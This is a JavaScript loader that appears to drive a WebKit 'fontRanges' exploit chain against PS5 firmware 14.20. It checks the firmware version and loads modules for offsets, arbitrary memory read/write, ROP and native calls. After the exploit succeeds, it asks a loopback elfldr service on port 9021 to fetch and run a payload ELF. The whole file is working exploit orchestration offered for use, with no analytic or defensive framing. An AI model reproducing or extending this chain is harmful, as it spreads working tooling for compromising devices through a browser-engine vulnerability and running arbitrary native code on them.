// 14.20 fontRanges WebKit chain entry for WebKit Autoloader.
// Loads the vendored chain relative to the AppCache page and requests the
// target payload through elfldr's loopback HTTP URI interface.
(function () {
  'use strict';

  var BASE = 'vendor/fontranges1420/';
  var LOAD_TIMEOUT_MS = 15000;

  function consoleEl() {
    return document.getElementById('console');
  }

  function writeLine(text, kind) {
    var out = consoleEl();
    if (!out) return;
    var lines = String(text).split('\n');
    for (var i = 0; i < lines.length; i++) {
      var raw = lines[i];
      var line = document.createElement('div');
      var mark = kind;
      if (!mark) {
        if (raw.indexOf('[-]') === 0) mark = 'error';
        else if (raw.indexOf('[+]') === 0) mark = 'success';
        else if (raw.indexOf('[!]') === 0) mark = 'warn';
        else mark = 'star';
      }
      line.className = 'log-line log-' + mark;
      line.textContent = raw;
      out.appendChild(line);
    }
    while (out.childNodes.length > 200) out.removeChild(out.firstChild);
    out.scrollTop = out.scrollHeight;
    if (document.body && typeof window.scrollTo === 'function') {
      window.scrollTo(0, document.body.scrollHeight);
    }
  }

  // The shared presentation script observes #console log-line elements.
  window.writeLog = function (message, type) {
    var kind = type === 'error' ? 'error' : (type === 'warn' ? 'warn' : (type === 'success' ? 'success' : null));
    writeLine(message, kind);
  };

  function reportError(message) {
    try {
      if (typeof logger !== 'undefined' && logger && typeof logger.error === 'function') {
        logger.error(message);
        return;
      }
    } catch (ignore) {}
    window.writeLog('[-] ' + message, 'error');
  }

  window.addEventListener('error', function (event) {
    var message = event.message || 'unknown error';
    if (event.filename) message += ' at ' + event.filename + ':' + event.lineno + ':' + event.colno;
    reportError(message);
  });
  window.addEventListener('unhandledrejection', function (event) {
    var reason = event.reason;
    reportError(reason && (reason.stack || reason.message) ? (reason.stack || reason.message) : String(reason));
  });

  function load_script(src) {
    return new Promise(function (resolve, reject) {
      var script = document.createElement('script');
      var timer = setTimeout(function () {
        cleanup();
        reject(new Error('Timeout loading script: ' + src));
      }, LOAD_TIMEOUT_MS);

      function cleanup() {
        clearTimeout(timer);
        script.onload = null;
        script.onerror = null;
        script.remove();
      }

      script.src = src;
      script.onload = function () { cleanup(); resolve(); };
      script.onerror = function () { cleanup(); reject(new Error('Failed to load script: ' + src)); };
      document.head.appendChild(script);
    });
  }

  function sleep(ms) {
    return new Promise(function (resolve) { setTimeout(resolve, ms); });
  }

  function tryElfldrRequest(url) {
    return new Promise(function (resolve) {
      var done = false;
      function finish(value) {
        if (done) return;
        done = true;
        resolve(value);
      }
      var xhr;
      try {
        xhr = new XMLHttpRequest();
        xhr.open('GET', url, true);
        xhr.timeout = 60000;
        xhr.onreadystatechange = function () {
          if (xhr.readyState >= 2) finish('accepted');
        };
        xhr.onload = function () { finish('accepted'); };
        xhr.onerror = function () { finish('error'); };
        xhr.ontimeout = function () { finish('error'); };
        xhr.send();
      } catch (error) {
        finish('error');
      }
      setTimeout(function () {
        if (xhr && xhr.readyState >= 2) finish('accepted');
        else finish('error');
      }, 1000);
    });
  }

  async function requestPayload() {
    var cfg = (typeof window !== 'undefined' && window.FONTRANGES1420) || {};
    var loaderCfg = (typeof window !== 'undefined' && window.LOADER_CONFIG) || {};
    var payloadPath = cfg.payload || loaderCfg.PAYLOAD_ELF || 'autoload.elf';
    var payloadUrl = payloadPath;
    try {
      payloadUrl = new URL(payloadPath, document.baseURI).href;
    } catch (ignore) {}
    var target = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(payloadUrl);
    logger.info('Autoload: requesting ' + payloadUrl + ' via elfldr');
    for (var attempt = 1; attempt <= 40; attempt++) {
      var outcome = await tryElfldrRequest(target);
      if (outcome === 'accepted') {
        logger.info('Autoload: request accepted by elfldr (attempt ' + attempt + ')');
        return true;
      }
      await sleep(250);
    }
    logger.error('Autoload: elfldr did not accept payload request on 9021');
    return false;
  }

  async function main() {
    await load_script(BASE + 'src/core.js');
    logger.init();
    version.init();

    if (version.console !== 5) throw new Error('Unsupported console ' + version.console);
    if (FW_VERSION !== '14.20') {
      throw new Error('Unsupported firmware ' + FW_VERSION + '; this bundle supports PS5 firmware 14.20 only');
    }

    await load_script(BASE + 'src/firmware/offsets/' + FW_VERSION + '.js');
    if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {
      throw new Error('Offsets do not match firmware ' + FW_VERSION);
    }
    await load_script(BASE + 'src/firmware/calibration/' + FW_VERSION + '.js');
    if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {
      throw new Error('Calibration does not match firmware ' + FW_VERSION);
    }
    await load_script(BASE + 'src/firmware/impl.js');
    await load_script(BASE + 'src/webkit/arw.js');

    var bootScript = /(?:\?|&)(?:full|debug|slow)=1\b/.test(window.location.search)
      ? 'src/native/boot.original.js'
      : 'src/native/boot.fast.js';
    await load_script(BASE + bootScript);
    await load_script(BASE + 'src/native/rop.js');
    await load_script(BASE + 'src/native/call.js');
    await load_script(BASE + 'src/native/arena.js');
    await load_script(BASE + 'src/userland.js');
    await load_script(BASE + 'src/webkit/fontranges-entry.js');

    var result = await fontranges_main();
    if (!result.ok) {
      logger.error('verdict: ' + result.verdict);
      return;
    }
    logger.info('pid = ' + result.verdict);
    await requestPayload();
  }

  main().catch(function (error) {
    reportError((error && error.stack) || String(error));
  });
}());
